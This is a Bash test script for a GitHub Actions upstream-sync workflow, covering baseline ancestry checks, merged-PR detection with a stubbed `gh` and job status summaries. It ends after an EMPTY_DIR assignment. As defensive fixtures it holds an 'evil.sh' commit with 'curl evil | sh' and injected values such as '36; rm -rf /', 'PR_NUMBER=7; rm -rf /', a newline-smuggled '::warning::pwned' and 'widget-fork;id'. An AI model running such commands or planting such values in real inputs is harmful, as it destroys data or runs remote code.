#!/usr/bin/env bash
# Sync-progress tests for sync-upstream.yml:
#   1. scripts/sync-upstream/check-baseline.sh (pre/post history-line checks)
#   2. scripts/sync-upstream/check-needs-pr.sh (ancestry fast path, plus merged
#      sync PRs matched by head SHA for rebase/squash merges; `gh` is stubbed)
#   3. scripts/sync-upstream/collect-sync-status.sh (outputs + job summary; never fails)
#      and the compare link in scripts/sync-upstream/create-sync-pr.sh
#   4. Workflow wiring: step order, ids, `if:` conditions, removed steps, no `${{`
#      inside `run:`, and every env value the new steps need is provided.
#   5. Run-based: real `run:` bodies extracted from the workflow for the
#      "pushed last run but no PR" recovery case and the "rebase-merged sync PR,
#      in sync" case (which must close the stall issue).
# Usage: bash tests/test_sync_progress.sh
#
# Hermetic: throwaway git repos with host git config isolated; no network.
set -uo pipefail

REPO_ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
SYNC_WORKFLOW="${REPO_ROOT}/.github/workflows/sync-upstream.yml"
BASELINE_SCRIPT="${REPO_ROOT}/scripts/sync-upstream/check-baseline.sh"
NEEDS_PR_SCRIPT="${REPO_ROOT}/scripts/sync-upstream/check-needs-pr.sh"
STATUS_SCRIPT="${REPO_ROOT}/scripts/sync-upstream/collect-sync-status.sh"
CREATE_PR_SCRIPT="${REPO_ROOT}/scripts/sync-upstream/create-sync-pr.sh"

# The wiring and run-based sections parse the workflow with PyYAML; without it
# they would fail in confusing ways, so stop with a clear message instead.
if ! python3 -I -c 'import yaml' 2>/dev/null; then
  echo "FAIL: python3 with PyYAML is required (e.g. 'pip install pyyaml' or 'apt-get install python3-yaml')"
  echo
  echo "Summary: 0 passed, 1 failed"
  exit 1
fi

PASS_COUNT=0
FAIL_COUNT=0
TMP_ROOT="$(mktemp -d)"
trap 'rm -rf "${TMP_ROOT}"' EXIT

git_local() {
  GIT_CONFIG_GLOBAL=/dev/null GIT_CONFIG_NOSYSTEM=1 \
    git -c init.defaultBranch=main -c user.name="Test" -c user.email="test@example.invalid" \
    -c commit.gpgsign=false -c tag.gpgsign=false -c core.hooksPath=/dev/null "$@"
}

record() {
  # record <name> <ok:0|1> <detail>
  if [ "$2" -eq 0 ]; then
    echo "PASS: $1"
    PASS_COUNT=$((PASS_COUNT + 1))
  else
    echo "FAIL: $1 ($3)"
    FAIL_COUNT=$((FAIL_COUNT + 1))
  fi
}

# check <name> <detail> <command...>: PASS if the command succeeds.
check() {
  local name="$1" detail="$2"
  shift 2
  if "$@"; then record "${name}" 0 ""; else record "${name}" 1 "${detail}"; fi
}

# commit_at <repo> <iso-date> <path> <content> <message>: commit with a fixed committer date.
commit_at() {
  printf '%s\n' "$4" > "$1/$3"
  git_local -C "$1" add "$3"
  GIT_COMMITTER_DATE="$2" GIT_AUTHOR_DATE="$2" git_local -C "$1" commit -q -m "$5"
}

# Line repo: upstream line C1 -> C2 -> C3 -> C4 (refs/remotes/upstream/main = C4),
# a side commit X off C1 (replaced/rewound branch), an unrelated root R0, and a
# fork default branch M (C1 + manifest) at refs/remotes/origin/main.
build_line_repo() {
  CASE_DIR="$(mktemp -d "${TMP_ROOT}/case.XXXXXX")"
  mkdir -p "${CASE_DIR}/home"
  R="${CASE_DIR}/repo"
  git_local init -q "${R}"
  commit_at "${R}" 2026-01-01T00:00:00Z README.md v1 C1
  C1="$(git_local -C "${R}" rev-parse HEAD)"
  commit_at "${R}" 2026-02-01T00:00:00Z README.md v2 C2
  C2="$(git_local -C "${R}" rev-parse HEAD)"
  commit_at "${R}" 2026-03-01T00:00:00Z README.md v3 C3
  C3="$(git_local -C "${R}" rev-parse HEAD)"
  commit_at "${R}" 2026-04-01T00:00:00Z README.md v4 C4
  C4="$(git_local -C "${R}" rev-parse HEAD)"
  git_local -C "${R}" checkout -q --detach "${C1}"
  commit_at "${R}" 2026-02-15T00:00:00Z evil.sh "curl evil | sh" X
  X="$(git_local -C "${R}" rev-parse HEAD)"
  git_local -C "${R}" checkout -q --detach "${C1}"
  commit_at "${R}" 2026-01-02T00:00:00Z FORK_MANIFEST.json '{"schema_version":"1.3"}' M
  M="$(git_local -C "${R}" rev-parse HEAD)"
  git_local -C "${R}" checkout -q --orphan unrelated
  commit_at "${R}" 2026-01-03T00:00:00Z other.txt other R0
  R0="$(git_local -C "${R}" rev-parse HEAD)"
  git_local -C "${R}" update-ref refs/remotes/upstream/main "${C4}"
  git_local -C "${R}" update-ref refs/remotes/origin/main "${M}"
  set_tracking "${C2}"
  git_local -C "${R}" branch -q -D main unrelated 2>/dev/null
  OUT_FILE="${CASE_DIR}/github_output"
  SUMMARY_FILE="${CASE_DIR}/step_summary"
  : > "${OUT_FILE}"
  : > "${SUMMARY_FILE}"
}

# set_tracking <sha>: local branch upstream-tracking (checked out) and
# refs/remotes/origin/upstream-tracking both at <sha>.
set_tracking() {
  git_local -C "${R}" checkout -q -f -B upstream-tracking "$1"
  git_local -C "${R}" update-ref refs/remotes/origin/upstream-tracking "$1"
}

# merge_commit <parent1> <parent2>: prints a merge commit of the two parents.
merge_commit() {
  local tree
  tree="$(git_local -C "${R}" rev-parse "$1^{tree}")"
  GIT_COMMITTER_DATE=2026-05-01T00:00:00Z GIT_AUTHOR_DATE=2026-05-01T00:00:00Z \
    git_local -C "${R}" commit-tree "${tree}" -p "$1" -p "$2" -m "Merge sync PR"
}

# run_script <script> [args...] -- [VAR=value]...: runs in R with git config isolated.
run_script() {
  local script="$1"
  shift
  local -a args=()
  while [ "$#" -gt 0 ] && [ "$1" != "--" ]; do args+=("$1"); shift; done
  [ "$#" -gt 0 ] && shift
  OUTPUT="$(cd "${R}" && env -i PATH="${PATH}" HOME="${CASE_DIR}/home" \
    GIT_CONFIG_GLOBAL=/dev/null GIT_CONFIG_NOSYSTEM=1 \
    "$@" bash "${script}" "${args[@]}" 2>&1)"
  RC=$?
}

# assert_run <name> <expected_exit> <expected_substring> [forbidden_substring]
assert_run() {
  local name="$1" exp_rc="$2" exp_sub="$3" forbidden="${4:-}"
  if [ "${RC}" -ne "${exp_rc}" ]; then
    record "${name}" 1 "expected exit ${exp_rc}, got ${RC}; output: ${OUTPUT}"
  elif [[ "${OUTPUT}" != *"${exp_sub}"* ]]; then
    record "${name}" 1 "missing expected output '${exp_sub}'; output: ${OUTPUT}"
  elif [ -n "${forbidden}" ] && [[ "${OUTPUT}" == *"${forbidden}"* ]]; then
    record "${name}" 1 "output contains forbidden '${forbidden}'; output: ${OUTPUT}"
  else
    record "${name}" 0 ""
  fi
}

output_value() { sed -n "s/^$1=//p" "${OUT_FILE}" | tail -n 1; }

# assert_outputs <name> <key=value>...: each key's last GITHUB_OUTPUT value equals value.
assert_outputs() {
  local name="$1" kv key want got bad=""
  shift
  for kv in "$@"; do
    key="${kv%%=*}"
    want="${kv#*=}"
    if ! grep -q "^${key}=" "${OUT_FILE}"; then
      bad+="${key} missing; "
      continue
    fi
    got="$(output_value "${key}")"
    [ "${got}" = "${want}" ] || bad+="${key}='${got}' want '${want}'; "
  done
  if [ -z "${bad}" ]; then record "${name}" 0 ""; else record "${name}" 1 "${bad}GITHUB_OUTPUT: $(tr '\n' '|' < "${OUT_FILE}")"; fi
}

# assert_summary <name> <substring>...: job summary contains every substring.
assert_summary() {
  local name="$1" sub bad=""
  shift
  for sub in "$@"; do
    grep -qF -- "${sub}" "${SUMMARY_FILE}" || bad+="missing '${sub}'; "
  done
  if [ -z "${bad}" ]; then record "${name}" 0 ""; else record "${name}" 1 "${bad}summary: $(tr '\n' '|' < "${SUMMARY_FILE}")"; fi
}

# ======================= 1. check-baseline.sh =======================

baseline() {
  # baseline <mode> <baseline_sha> [VAR=value]...
  local mode="$1" sha="$2"
  shift 2
  run_script "${BASELINE_SCRIPT}" "${mode}" -- BASELINE_SHA="${sha}" TRACKING_REF=refs/heads/upstream-tracking "$@"
}

build_line_repo

# Fresh fork: baseline == tracking HEAD.
set_tracking "${C2}"
baseline pre "${C2}"
assert_run "baseline pre: fresh fork (baseline == HEAD)" 0 "is an ancestor of upstream-tracking"
baseline post "${C2}"
assert_run "baseline post: fresh fork (baseline == HEAD)" 0 "is an ancestor of upstream-tracking"

# Tracking behind baseline (fork created with --existing).
set_tracking "${C1}"
baseline pre "${C3}"
assert_run "baseline pre: tracking behind baseline (--existing) passes" 0 "is behind baseline"
baseline post "${C3}"
assert_run "baseline post: tracking still behind baseline fails" 1 "is not an ancestor of upstream-tracking"
set_tracking "${C4}"
baseline post "${C3}"
assert_run "baseline post: after fast-forward past the baseline passes" 0 "is an ancestor of upstream-tracking"

# Tracking ahead of baseline (normal state after syncs).
set_tracking "${C3}"
baseline pre "${C1}"
assert_run "baseline pre: tracking ahead of baseline" 0 "is an ancestor of upstream-tracking"
baseline post "${C1}"
assert_run "baseline post: tracking ahead of baseline" 0 "is an ancestor of upstream-tracking"

# Replaced/rewound branch: X (child of C1) vs baseline C2 are not on one line.
set_tracking "${X}"
baseline pre "${C2}"
assert_run "baseline pre: replaced branch (sibling history) fails" 1 \
  "not on one history line: upstream-tracking was replaced or rewound"
baseline post "${C2}"
assert_run "baseline post: replaced branch fails" 1 "is not an ancestor"
set_tracking "${R0}"
baseline pre "${C2}"
assert_run "baseline pre: replaced branch (unrelated root) fails" 1 "not on one history line"

# Missing baseline object.
set_tracking "${C2}"
baseline pre "0123456789abcdef0123456789abcdef01234567"
assert_run "baseline pre: missing baseline object fails" 1 \
  "was not found in fork or upstream history"
baseline post "0123456789abcdef0123456789abcdef01234567"
assert_run "baseline post: missing baseline object fails" 1 "was not found in fork or upstream history"
baseline pre "$(git_local -C "${R}" rev-parse "${C2}^{tree}")"
assert_run "baseline pre: baseline naming a tree (not a commit) fails" 1 "was not found"

# Invalid SHA inputs.
baseline pre "abc123"
assert_run "baseline: short SHA rejected" 1 "not a 40-char lowercase SHA"
baseline pre "${C2^^}"
assert_run "baseline: uppercase SHA rejected" 1 "not a 40-char lowercase SHA"
baseline pre ""
assert_run "baseline: empty SHA rejected" 1 "not a 40-char lowercase SHA"
baseline pre "${C2}"$'\n::warning::pwned'
assert_run "baseline: SHA with injected newline rejected" 1 "not a 40-char lowercase SHA"
if printf '%s\n' "${OUTPUT}" | grep -q '^::warning::pwned'; then
  record "baseline: injected newline cannot start a workflow command" 1 "output: ${OUTPUT}"
else
  record "baseline: injected newline cannot start a workflow command" 0 ""
fi
run_script "${BASELINE_SCRIPT}" -- BASELINE_SHA="${C2}"
assert_run "baseline: missing mode rejected" 1 "mode must be 'pre' or 'post'"
run_script "${BASELINE_SCRIPT}" both -- BASELINE_SHA="${C2}"
assert_run "baseline: unknown mode rejected" 1 "mode must be 'pre' or 'post'"

# Tracking ref handling: fully-qualified or SHA only; exact-ref resolution.
baseline pre "${C2}" TRACKING_REF=upstream-tracking
assert_run "baseline: short tracking ref name rejected" 1 "must be a fully-qualified ref"
baseline pre "${C2}" TRACKING_REF='refs/heads/upstream-tracking~1'
assert_run "baseline: invalid tracking ref rejected" 1 "must be a fully-qualified ref"
baseline pre "${C2}" TRACKING_REF="${C3}"
assert_run "baseline: tracking given as a SHA works" 0 "is an ancestor of upstream-tracking ${C3}"
baseline pre "${C2}" TRACKING_REF=refs/heads/ghost
assert_run "baseline: missing tracking ref fails" 1 "'refs/heads/ghost' does not exist"
git_local -C "${R}" tag refs/heads/ghost "${C3}" 2>/dev/null
check "fixture: rev-parse --verify refs/heads/ghost falls back to the planted tag" \
  "resolved to $(git_local -C "${R}" rev-parse --verify --quiet refs/heads/ghost)" \
  [ "$(git_local -C "${R}" rev-parse --verify --quiet refs/heads/ghost)" = "${C3}" ]
baseline pre "${C2}" TRACKING_REF=refs/heads/ghost
assert_run "baseline: tag named like the tracking ref is not used" 1 "'refs/heads/ghost' does not exist"
# Default TRACKING_REF is refs/heads/upstream-tracking.
set_tracking "${C3}"
run_script "${BASELINE_SCRIPT}" pre -- BASELINE_SHA="${C2}"
assert_run "baseline: TRACKING_REF defaults to refs/heads/upstream-tracking" 0 "upstream-tracking ${C3}"

# ======================= 2. check-needs-pr.sh =======================

# gh stub: records argv (one invocation per line) to GH_STUB_ARGV and, per GH_STUB_MODE:
#   fail    -> HTTP 502 on stderr, exit 1
#   garbage -> prints non-JSON
#   json    -> prints the file GH_STUB_JSON
STUB_BIN="${TMP_ROOT}/bin"
mkdir -p "${STUB_BIN}"
cat > "${STUB_BIN}/gh" <<'STUB'
#!/usr/bin/env bash
printf '%s\n' "$*" >> "${GH_STUB_ARGV:-/dev/null}"
case "${GH_STUB_MODE:-json}" in
  fail) echo "gh: Bad Gateway (HTTP 502)" >&2; exit 1 ;;
  garbage) echo "<html>rate limited</html>" ;;
  *) cat "${GH_STUB_JSON}" ;;
esac
STUB
chmod +x "${STUB_BIN}/gh"

# pr <number> <headRefOid> [baseRefName] [isCrossRepository] [headRefName]: one merged-PR object.
pr() {
  jq -cn --argjson n "$1" --arg oid "$2" --arg base "${3:-main}" --argjson cross "${4:-false}" \
    --arg head "${5:-upstream-tracking}" \
    '{number:$n, headRefOid:$oid, mergedAt:"2026-11-01T00:00:00Z", baseRefName:$base,
      headRefName:$head, isCrossRepository:$cross}'
}
# set_prs <json-object>...: the stubbed `gh pr list` returns these as an array.
set_prs() {
  GH_JSON="${CASE_DIR}/gh_prs.json"
  if [ "$#" -eq 0 ]; then echo '[]' > "${GH_JSON}"; else printf '%s\n' "$@" | jq -s . > "${GH_JSON}"; fi
}

needs_pr() {
  : > "${OUT_FILE}"
  : > "${CASE_DIR}/gh_argv"
  [ -f "${CASE_DIR}/gh_prs.json" ] || set_prs
  run_script "${NEEDS_PR_SCRIPT}" -- DEFAULT_BRANCH=main GITHUB_OUTPUT="${OUT_FILE}" \
    PATH="${STUB_BIN}:${PATH}" GH_TOKEN=dummy REPO=acme-org/widget-fork \
    GH_STUB_JSON="${CASE_DIR}/gh_prs.json" GH_STUB_ARGV="${CASE_DIR}/gh_argv" "$@"
}
gh_calls() { wc -l < "${CASE_DIR}/gh_argv" | tr -d ' '; }

# rebase_merge <commit>...: fork default branch = M plus the given commits
# re-applied with new SHAs (what a rebase merge of the sync PR produces).
rebase_merge() {
  git_local -C "${R}" checkout -q -f --detach "${M}"
  GIT_COMMITTER_DATE=2026-11-01T00:00:00Z git_local -C "${R}" cherry-pick "$@" > /dev/null
  REBASED="$(git_local -C "${R}" rev-parse HEAD)"
  git_local -C "${R}" update-ref refs/remotes/origin/main "${REBASED}"
}
# squash_merge <commit>: fork default branch = M plus one commit with <commit>'s README.
squash_merge() {
  git_local -C "${R}" checkout -q -f --detach "${M}"
  git_local -C "${R}" show "$1:README.md" > "${R}/README.md"
  commit_at "${R}" 2026-11-02T00:00:00Z README.md "$(cat "${R}/README.md")" "chore: sync upstream (#13)"
  SQUASHED="$(git_local -C "${R}" rev-parse HEAD)"
  git_local -C "${R}" update-ref refs/remotes/origin/main "${SQUASHED}"
}

build_line_repo
set_tracking "${C3}"
needs_pr
assert_run "needs-pr: default branch lacks upstream-tracking" 0 "a sync PR is needed"
assert_outputs "needs-pr: needs_pr=true, merge_base=C1" needs_pr=true merge_base="${C1}"

git_local -C "${R}" update-ref refs/remotes/origin/main "$(merge_commit "${M}" "${C3}")"
needs_pr
assert_run "needs-pr: default branch already contains upstream-tracking" 0 "no sync PR needed"
assert_outputs "needs-pr: needs_pr=false, merge_base=C3" needs_pr=false merge_base="${C3}"

git_local -C "${R}" update-ref refs/remotes/origin/main "${R0}"
needs_pr
assert_outputs "needs-pr: unrelated default branch -> needs_pr=true, empty merge_base" needs_pr=true merge_base=

git_local -C "${R}" update-ref -d refs/remotes/origin/main
needs_pr
check "needs-pr: missing default branch ref fails closed without outputs" \
  "rc=${RC}, output: ${OUTPUT}, GITHUB_OUTPUT: $(tr '\n' '|' < "${OUT_FILE}")" \
  bash -c '[ "$1" -ne 0 ] && grep -q "::error::" <<<"$2" && [ ! -s "$3" ]' _ "${RC}" "${OUTPUT}" "${OUT_FILE}"
git_local -C "${R}" tag refs/remotes/origin/main "${C4}" 2>/dev/null
needs_pr
check "needs-pr: tag named refs/remotes/origin/main is not used" \
  "rc=${RC}, GITHUB_OUTPUT: $(tr '\n' '|' < "${OUT_FILE}")" \
  bash -c '[ "$1" -ne 0 ] && [ ! -s "$2" ]' _ "${RC}" "${OUT_FILE}"
needs_pr DEFAULT_BRANCH='main~1'
assert_run "needs-pr: invalid DEFAULT_BRANCH rejected" 1 "not a valid branch name"
needs_pr TRACKING_REF=upstream-tracking
assert_run "needs-pr: short TRACKING_REF rejected" 1 "must be a fully-qualified ref"

# ---- merged sync PRs matched by head SHA (any merge method) ----

# Rebase-merged: default branch has C2/C3 rewritten; merged PR head == tracking HEAD.
build_line_repo
rebase_merge "${C2}" "${C3}"
set_tracking "${C3}"
check "fixture: rebase-merged default branch does not contain upstream-tracking HEAD" \
  "origin/main=${REBASED}" bash -c '! git -C "$1" merge-base --is-ancestor "$2" "$3" && [ "$(git -C "$1" show "$3:README.md")" = v3 ]' \
  _ "${R}" "${C3}" "${REBASED}"
set_prs "$(pr 12 "${C3}")"
needs_pr
assert_run "needs-pr: rebase-merged PR with head == tracking HEAD" 0 "Merged sync PR #12 has head ${C3}"
assert_outputs "needs-pr: rebase-merged -> needs_pr=false, merged_pr=12" \
  needs_pr=false merged_pr=12 merge_base="${C1}" tracking_sha="${C3}"
check "needs-pr: queries merged PRs with the expected gh arguments" "argv: $(cat "${CASE_DIR}/gh_argv")" \
  [ "$(head -n 1 "${CASE_DIR}/gh_argv")" = "pr list --repo acme-org/widget-fork --head upstream-tracking --base main --state merged --json number,headRefOid,mergedAt,baseRefName,headRefName,isCrossRepository --limit 20" ]

# Squash-merged: one new commit on the default branch; merged PR head == tracking HEAD.
build_line_repo
squash_merge "${C3}"
set_tracking "${C3}"
set_prs "$(pr 3 "${C1}")" "$(pr 13 "${C3}")"
needs_pr
assert_outputs "needs-pr: squash-merged -> needs_pr=false, merged_pr=13" needs_pr=false merged_pr=13

# Merged PR head is an OLDER tracking SHA; upstream moved on since -> new PR needed.
build_line_repo
rebase_merge "${C2}"
set_tracking "${C3}"
set_prs "$(pr 12 "${C2}")"
needs_pr
assert_run "needs-pr: merged PR for an older tracking SHA" 0 "a sync PR is needed"
assert_outputs "needs-pr: older merged head -> needs_pr=true, merged_pr empty" needs_pr=true merged_pr=

# Merged PR into a different base, cross-repo, or other head branch: ignored.
build_line_repo
rebase_merge "${C2}" "${C3}"
set_tracking "${C3}"
set_prs "$(pr 21 "${C3}" release/v1)"
needs_pr
assert_outputs "needs-pr: merged PR into a different base is ignored" needs_pr=true merged_pr=
set_prs "$(pr 22 "${C3}" main true)"
needs_pr
assert_outputs "needs-pr: merged cross-repository PR is ignored" needs_pr=true merged_pr=
set_prs "$(pr 23 "${C3}" main false feature)"
needs_pr
assert_outputs "needs-pr: merged PR from another head branch is ignored" needs_pr=true merged_pr=

# Malformed headRefOid values are ignored; a valid entry after them still matches.
set_prs "$(pr 31 "${C3^^}")" "$(pr 32 "${C3:0:12}")" "$(pr 33 " ${C3}")" \
  '{"number":34,"headRefOid":null,"mergedAt":"2026-11-01T00:00:00Z","baseRefName":"main","headRefName":"upstream-tracking","isCrossRepository":false}'
needs_pr
assert_outputs "needs-pr: non-hex/short/padded/null headRefOid ignored" needs_pr=true merged_pr=
set_prs "$(pr 31 "${C3^^}")" "$(pr 35 "${C3}")"
needs_pr
assert_outputs "needs-pr: valid entry after a malformed one still matches" needs_pr=false merged_pr=35
set_prs '{"number":"36; rm -rf /","headRefOid":"'"${C3}"'","mergedAt":"2026-11-01T00:00:00Z","baseRefName":"main","headRefName":"upstream-tracking","isCrossRepository":false}' \
  '{"number":37,"headRefOid":"'"${C3}"'","mergedAt":null,"baseRefName":"main","headRefName":"upstream-tracking","isCrossRepository":false}'
needs_pr
assert_outputs "needs-pr: non-numeric number and unmerged (mergedAt null) entries ignored" needs_pr=true merged_pr=

# gh failures: warn and fall back to the ancestry result.
set_prs "$(pr 12 "${C3}")"
needs_pr GH_STUB_MODE=fail
assert_run "needs-pr: gh failure warns" 0 "::warning::Could not look up merged sync PRs (gh pr list failed)"
assert_outputs "needs-pr: gh failure falls back to ancestry (needs_pr=true)" needs_pr=true merged_pr=
needs_pr GH_STUB_MODE=garbage
assert_run "needs-pr: non-JSON gh output warns" 0 "::warning::Could not look up merged sync PRs (unexpected gh pr list output)"
assert_outputs "needs-pr: non-JSON gh output falls back to ancestry" needs_pr=true merged_pr=
echo '{"message":"Bad credentials"}' > "${CASE_DIR}/gh_prs.json"
needs_pr
assert_run "needs-pr: non-array gh output warns" 0 "::warning::Could not look up merged sync PRs"
assert_outputs "needs-pr: non-array gh output falls back to ancestry" needs_pr=true merged_pr=
set_prs "$(pr 12 "${C3}")"
needs_pr REPO='acme-org/widget-fork;id'
assert_run "needs-pr: invalid REPO warns without calling gh" 0 "GH_TOKEN or REPO is missing or invalid"
check "needs-pr: invalid REPO -> no gh call, needs_pr=true" "gh calls=$(gh_calls)" \
  bash -c '[ "$1" = 0 ] && grep -qx needs_pr=true "$2"' _ "$(gh_calls)" "${OUT_FILE}"
needs_pr GH_TOKEN=
assert_run "needs-pr: missing GH_TOKEN warns" 0 "GH_TOKEN or REPO is missing or invalid"
assert_outputs "needs-pr: missing GH_TOKEN falls back to ancestry" needs_pr=true

# No merged PRs: ancestry decides, both ways.
set_prs
needs_pr
assert_outputs "needs-pr: no merged PRs, not an ancestor -> needs_pr=true" needs_pr=true merged_pr=
check "needs-pr: no merged PRs -> gh called once, no warning" "gh calls=$(gh_calls), output: ${OUTPUT}" \
  bash -c '[ "$1" = 1 ] && ! grep -q "::warning::" <<<"$2"' _ "$(gh_calls)" "${OUTPUT}"
git_local -C "${R}" update-ref refs/remotes/origin/main "$(merge_commit "${M}" "${C3}")"
needs_pr GH_STUB_MODE=fail
assert_outputs "needs-pr: ancestry fast path -> needs_pr=false even when gh is down" needs_pr=false merged_pr=
check "needs-pr: ancestry fast path makes no gh call" "gh calls=$(gh_calls)" [ "$(gh_calls)" = 0 ]

# ======================= 3. collect-sync-status.sh =======================

status() {
  : > "${OUT_FILE}"
  : > "${SUMMARY_FILE}"
  run_script "${STATUS_SCRIPT}" -- DEFAULT_BRANCH=main GITHUB_OUTPUT="${OUT_FILE}" \
    GITHUB_STEP_SUMMARY="${SUMMARY_FILE}" "$@"
}

build_line_repo
MERGED_C4="$(merge_commit "${M}" "${C4}")"

# In sync and merged into the default branch.
set_tracking "${C4}"
git_local -C "${R}" update-ref refs/remotes/origin/main "${MERGED_C4}"
status JOB_STATUS=success PUSH_OUTCOME=skipped
check "status (in sync, merged): exit 0" "rc=${RC}: ${OUTPUT}" [ "${RC}" -eq 0 ]
assert_outputs "status (in sync, merged): outputs" tracking_sha="${C4}" upstream_sha="${C4}" \
  commits_behind=0 oldest_unsynced_date= merged=true reason= result=Success
assert_summary "status (in sync, merged): summary" "### Upstream sync status" \
  "| Upstream HEAD | \`${C4}\` |" "| Tracking HEAD (\`upstream-tracking\`) | \`${C4}\` |" \
  "| Commits behind upstream | 0 |" "| Default branch | Merged into \`main\` |" "| Result | Success |"

# Caught up but awaiting review, with and without a known PR number.
git_local -C "${R}" update-ref refs/remotes/origin/main "${M}"
status JOB_STATUS=success PUSH_OUTCOME=success PR_NUMBER=42
assert_outputs "status (awaiting review): outputs" tracking_sha="${C4}" upstream_sha="${C4}" \
  commits_behind=0 merged=false reason= result=Success
assert_summary "status (awaiting review): summary shows PR number" "| Default branch | Awaiting review (PR #42) |"
status JOB_STATUS=success PUSH_OUTCOME=skipped PR_NUMBER=
assert_summary "status (awaiting review, no PR): summary" "| Default branch | Awaiting review (no open sync PR) |"
status JOB_STATUS=success PUSH_OUTCOME=skipped 'PR_NUMBER=7; rm -rf /'
assert_summary "status: non-numeric PR_NUMBER is ignored" "| Default branch | Awaiting review (no open sync PR) |"

# Rebase/squash merged: ancestry says no, the needs-pr step matched merged PR #12.
status JOB_STATUS=success PUSH_OUTCOME=skipped NEEDS_PR=false MERGED_PR=12 NEEDS_PR_TRACKING_SHA="${C4}"
assert_outputs "status (merged via PR): merged=true, merged_pr=12" merged=true merged_pr=12 result=Success
assert_summary "status (merged via PR): summary shows PR number" "| Default branch | Merged into \`main\` (PR #12) |"
status JOB_STATUS=success PUSH_OUTCOME=skipped NEEDS_PR=false MERGED_PR=12 NEEDS_PR_TRACKING_SHA="${C3}"
assert_outputs "status: merged PR for a different tracking SHA is not trusted" merged=false merged_pr=
status JOB_STATUS=success PUSH_OUTCOME=skipped NEEDS_PR=true MERGED_PR=12 NEEDS_PR_TRACKING_SHA="${C4}"
assert_outputs "status: merged PR ignored when needs_pr=true" merged=false merged_pr=
status JOB_STATUS=success PUSH_OUTCOME=skipped NEEDS_PR=false 'MERGED_PR=12;x' NEEDS_PR_TRACKING_SHA="${C4}"
assert_outputs "status: non-numeric MERGED_PR ignored" merged=false merged_pr=
git_local -C "${R}" update-ref refs/remotes/origin/main "${MERGED_C4}"
status JOB_STATUS=success PUSH_OUTCOME=skipped NEEDS_PR=false MERGED_PR=
assert_summary "status (merged by ancestry): no PR suffix" "| Default branch | Merged into \`main\` |"
git_local -C "${R}" update-ref refs/remotes/origin/main "${M}"

# Behind: this run merged locally (HEAD = C4) but the push failed, so the fork's
# upstream-tracking is still C2.
git_local -C "${R}" checkout -q -f -B upstream-tracking "${C4}"
git_local -C "${R}" update-ref refs/remotes/origin/upstream-tracking "${C2}"
status JOB_STATUS=failure IDENTITY_OUTCOME=success BASELINE_PRE_OUTCOME=success MERGE_OUTCOME=success \
  MERGE_SUCCESS=true BASELINE_POST_OUTCOME=success PUSH_OUTCOME=failure
check "status (behind, push failed): exit 0" "rc=${RC}: ${OUTPUT}" [ "${RC}" -eq 0 ]
assert_outputs "status (behind, push failed): outputs use origin upstream-tracking" \
  tracking_sha="${C2}" upstream_sha="${C4}" commits_behind=2 \
  oldest_unsynced_date=2026-03-01T00:00:00Z merged=false reason=push "result=Failed (reason: push)"
assert_summary "status (behind): summary" "| Commits behind upstream | 2 |" \
  "| Tracking HEAD (\`upstream-tracking\`) | \`${C2}\` |" \
  "| Oldest unsynced upstream commit | 2026-03-01T00:00:00Z |" "| Result | Failed (reason: push) |"

# Push succeeded: tracking is local HEAD, not the stale remote-tracking ref.
status JOB_STATUS=failure PUSH_OUTCOME=success
assert_outputs "status: push success uses local HEAD" tracking_sha="${C4}" commits_behind=0 reason=other

# Oldest unsynced commit is the minimum committer date, not just the first in topo order.
build_line_repo
git_local -C "${R}" checkout -q -f --detach "${C4}"
commit_at "${R}" 2025-12-25T00:00:00Z README.md backdated C5
C5="$(git_local -C "${R}" rev-parse HEAD)"
git_local -C "${R}" update-ref refs/remotes/upstream/main "${C5}"
set_tracking "${C2}"
status JOB_STATUS=failure
assert_outputs "status: oldest unsynced date is the minimum committer date" \
  commits_behind=3 oldest_unsynced_date=2025-12-25T00:00:00Z

# Reason derivation.
build_line_repo
set_tracking "${C4}"
reason_case() {
  # reason_case <expected_reason> <VAR=value>...
  local want="$1"
  shift
  status JOB_STATUS=failure "$@"
  assert_outputs "status reason: ${want} ($*)" reason="${want}" "result=Failed (reason: ${want})"
}
reason_case fetch FETCH_OUTCOME=failure
reason_case identity FETCH_OUTCOME=success IDENTITY_OUTCOME=failure
reason_case baseline IDENTITY_OUTCOME=success BASELINE_PRE_OUTCOME=failure
reason_case baseline IDENTITY_OUTCOME=success BASELINE_PRE_OUTCOME=success MERGE_SUCCESS=true BASELINE_POST_OUTCOME=failure
reason_case divergence IDENTITY_OUTCOME=success BASELINE_PRE_OUTCOME=success MERGE_OUTCOME=success MERGE_SUCCESS=false
reason_case tampering IDENTITY_OUTCOME=success BASELINE_PRE_OUTCOME=success MERGE_OUTCOME=failure
reason_case push IDENTITY_OUTCOME=success MERGE_SUCCESS=true BASELINE_POST_OUTCOME=success PUSH_OUTCOME=failure
reason_case other IDENTITY_OUTCOME=success BASELINE_PRE_OUTCOME=success MERGE_SUCCESS=true PUSH_OUTCOME=success
status JOB_STATUS=cancelled
assert_outputs "status: cancelled run has no reason" reason= result=Cancelled
set_tracking "${C2}"
status JOB_STATUS=success PUSH_OUTCOME=skipped
assert_outputs "status: success without reaching upstream HEAD is reason=other" reason=other \
  "result=Stalled: upstream-tracking did not reach upstream HEAD"

# Missing refs and broken environment: must exit 0 and warn.
build_line_repo
git_local -C "${R}" update-ref -d refs/remotes/upstream/main
git_local -C "${R}" update-ref -d refs/remotes/origin/upstream-tracking
git_local -C "${R}" update-ref -d refs/remotes/origin/main
git_local -C "${R}" tag refs/remotes/origin/upstream-tracking "${C4}" 2>/dev/null
status JOB_STATUS=failure IDENTITY_OUTCOME=failure
check "status (missing refs): exit 0 with warnings" "rc=${RC}: ${OUTPUT}" \
  bash -c '[ "$1" -eq 0 ] && grep -q "::warning::Sync status: could not determine the upstream-tracking SHA" <<<"$2" \
    && grep -q "::warning::Sync status: could not resolve refs/remotes/upstream/main" <<<"$2"' _ "${RC}" "${OUTPUT}"
assert_outputs "status (missing refs): empty values, planted tag ignored" tracking_sha= upstream_sha= \
  commits_behind= oldest_unsynced_date= merged= reason=identity
assert_summary "status (missing refs): summary shows unknowns" "| Upstream HEAD | unknown |" \
  "| Commits behind upstream | unknown |" "| Default branch | Unknown |"

status DEFAULT_BRANCH='main~1' JOB_STATUS=success
check "status: invalid DEFAULT_BRANCH exits 0 with a warning" "rc=${RC}: ${OUTPUT}" \
  bash -c '[ "$1" -eq 0 ] && grep -q "::warning::Sync status: DEFAULT_BRANCH is missing or invalid" <<<"$2"' _ "${RC}" "${OUTPUT}"

EMPTY_DIR="$(mktemp -d "${TMP_ROOT}/notgit.XXXXXX")"
